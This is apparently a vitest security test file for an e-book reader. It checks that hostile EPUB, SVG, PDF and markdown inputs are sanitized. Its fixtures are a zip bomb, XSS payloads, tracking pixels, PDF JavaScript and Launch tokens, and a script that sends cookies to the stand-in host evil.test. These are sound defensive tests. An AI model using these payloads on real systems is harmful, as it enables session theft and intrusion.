import { describe, it, expect } from "vitest";
import { zipSync, strToU8, strFromU8 } from "fflate";
import { parseEpubSync } from "../src/core/epub";
import { safeUnzip, sanitizeSvgText, scanPdfActiveTokens, isPdfMagic, isZipMagic } from "../src/core/book-safety";
import { renderAnswer } from "../src/ai/render";
import { evalMath, renderDiagram } from "../src/ai/diagram";

function buildEpub(entries: Record<string, string | Uint8Array>, opts: { fixed?: boolean } = {}): Uint8Array {
  const opf = `<?xml version="1.0" encoding="utf-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:title>Untrusted Book</dc:title>
    <dc:creator>Attacker</dc:creator>
    <dc:language>en</dc:language>
    ${opts.fixed ? '<meta property="rendition:layout">pre-paginated</meta>' : ""}
  </metadata>
  <manifest>
    <item id="ch1" href="ch1.xhtml" media-type="application/xhtml+xml"/>
    ${entries["OEBPS/pic.svg"] ? '<item id="svg1" href="pic.svg" media-type="image/svg+xml"/>' : ""}
  </manifest>
  <spine><itemref idref="ch1"/></spine>
</package>`;
  const files: Record<string, Uint8Array> = {
    "META-INF/container.xml": strToU8(`<?xml version="1.0"?><container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container"><rootfiles><rootfile full-path="OEBPS/content.opf" media-type="application/oebps-package+xml"/></rootfiles></container>`),
    "OEBPS/content.opf": strToU8(opf),
  };
  for (const [k, v] of Object.entries(entries)) files[k] = typeof v === "string" ? strToU8(v) : v;
  return zipSync(files, { level: 6 });
}

describe("untrusted book & renderer security", () => {
  it("blocks zip bombs by total size and compression ratio", () => {
    // 6 MB of zeros compresses to ~6 KB (>1000x ratio)
    const bomb = zipSync({ "payload.txt": new Uint8Array(6 * 1024 * 1024) }, { level: 9 });
    expect(() => safeUnzip(bomb)).toThrow(/zip bomb|unsafe compression/i);
    expect(() => safeUnzip(bomb, { maxTotalBytes: 1024 * 1024, maxRatio: 10000 })).toThrow(/zip bomb|expands/i);
    // Too many entries
    const many: Record<string, Uint8Array> = {};
    for (let i = 0; i < 60; i++) many[`f${i}.txt`] = strToU8("x");
    expect(() => safeUnzip(zipSync(many), { maxEntries: 50 })).toThrow(/too many files/i);
    // Bad magic bytes
    expect(isZipMagic(strToU8("<html>not a zip</html>"))).toBe(false);
    expect(isPdfMagic(strToU8("%PDF-1.7\n"))).toBe(true);
    expect(isPdfMagic(strToU8("MZ\x90\x00exe"))).toBe(false);
  });

  it("strips scripts, iframes, handlers, javascript: links, and tracking pixels from reflowable EPUBs", () => {
    const hostile = `<?xml version="1.0" encoding="utf-8"?>
<html xmlns="http://www.w3.org/1999/xhtml">
<head><meta http-equiv="refresh" content="0;url=https://evil.test"/><base href="https://evil.test/"/></head>
<body onload="alert(1)">
  <script>fetch("https://evil.test/steal?d="+document.cookie)</script>
  <iframe src="https://evil.test/phish"></iframe>
  <object data="https://evil.test/x.swf"></object>
  <p onclick="alert(2)">Safe text <a href="javascript:alert(3)">click</a> <a href="data:text/html,<script>alert(4)</script>">data</a></p>
  <img src="https://evil.test/tracker.gif" alt="pixel"/>
  <img src="pic.svg" alt="diagram"/>
  <a href="ch1.xhtml#%ZZbad">bad pct</a>
</body></html>`;
    const evilSvg = `<svg xmlns="http://www.w3.org/2000/svg" onload="alert(9)"><script>alert(10)</script><foreignObject><html><body onload="x()"></body></html></foreignObject><image xlink:href="https://evil.test/track.png"/><rect width="10" height="10"/></svg>`;
    const bytes = buildEpub({ "OEBPS/ch1.xhtml": hostile, "OEBPS/pic.svg": evilSvg });
    const parsed = parseEpubSync(bytes, "deadbeef01234567", Date.now());
    const html = parsed.doc.sections[0].html;

    expect(html).toContain("Safe text");
    expect(html).not.toMatch(/<script|<iframe|<object|onload=|onclick=|javascript:|data:text\/html|evil\.test/i);
    // Embedded SVG image is also sanitized
    const cleanedSvg = strFromU8(parsed.images["OEBPS/pic.svg"]);
    expect(cleanedSvg).toContain("<rect");
    expect(cleanedSvg).not.toMatch(/<script|<foreignObject|onload=|evil\.test/i);
  });

  it("seals fixed-layout EPUBs with strict CSP and blocks external tracking URLs", () => {
    const fixedHtml = `<?xml version="1.0" encoding="utf-8"?>
<html xmlns="http://www.w3.org/1999/xhtml"><head>
<meta name="viewport" content="width=800, height=1200"/>
<meta http-equiv="refresh" content="0;url=https://evil.test"/>
<style>@import url("https://evil.test/a.css"); body { background: url("https://evil.test/bg.png"); }</style>
</head><body onclick="evil()">
<script type="text/javascript">alert(1)</script >
<iframe src="https://evil.test/f"></iframe>
<img src="https://evil.test/pixel.png"/>
<p>Page one</p>
</body></html>`;
    const bytes = buildEpub({ "OEBPS/ch1.xhtml": fixedHtml }, { fixed: true });
    const parsed = parseEpubSync(bytes, "feedface01234567", Date.now());
    const html = parsed.doc.sections[0].html;

    expect(html).toContain("Content-Security-Policy");
    expect(html).toContain("default-src 'none'");
    expect(html).not.toMatch(/<script|<iframe|onclick=|@import|evil\.test|http-equiv="refresh"/i);
  });

  it("sanitizes standalone SVG payloads against XSS and remote exfiltration", () => {
    const out = sanitizeSvgText(`<svg onload=alert(1)><script>evil()</script><a href="javascript:alert(2)"><rect/></a><image href="https://evil.test/t.png"/></svg>`);
    expect(out).toContain("<rect/>");
    expect(out).not.toMatch(/onload|<script|javascript:|evil\.test/i);
  });

  it("detects active PDF tokens while leaving clean PDFs unflagged", () => {
    const activePdf = strToU8("%PDF-1.7\n1 0 obj << /S /JavaScript /JS (app.alert(1)) /Launch (cmd.exe) >> endobj");
    const tokens = scanPdfActiveTokens(activePdf);
    expect(tokens).toContain("JavaScript");
    expect(tokens).toContain("JS");
    expect(tokens).toContain("Launch");

    const cleanPdf = strToU8("%PDF-1.7\n1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj");
    expect(scanPdfActiveTokens(cleanPdf)).toEqual([]);
  });

  it("blocks dangerous markdown URLs, raw HTML, and math-eval stack DoS", () => {
    const html = renderAnswer(`Hello <script>alert(1)</script> [bad](  javascript:alert(1)) [ctrl](https://ok.test\nfoo) [good](https://example.com) ![img](https://evil.test/leak.png)`);
    expect(html).not.toContain("<script>");
    expect(html).not.toMatch(/href="[^"]*javascript:/i);
    expect(html).not.toContain("<img");
    expect(html).toContain(`href="https://example.com"`);

    // Math evaluator rejects deep nesting and overlong expressions safely
    const deep = "(".repeat(200) + "x" + ")".repeat(200);
    expect(Number.isNaN(evalMath(deep, 2))).toBe(true);
    expect(Number.isNaN(evalMath("1+".repeat(100) + "1", 0))).toBe(true);
    expect(evalMath("x^2 + 1", 3)).toBe(10);

    // Semantic diagram escapes HTML/XSS in labels
    const diag = renderDiagram(JSON.stringify({
      type: "process",
      title: `<img src=x onerror=alert(1)>`,
      nodes: [
        { id: "a", label: `<script>alert(1)</script>` },
        { id: "b", label: `Safe` },
      ],
    }));
    expect(diag).toBeTruthy();
    expect(diag).not.toContain("<script>");
    expect(diag).not.toContain("<img src=x");
  });
});
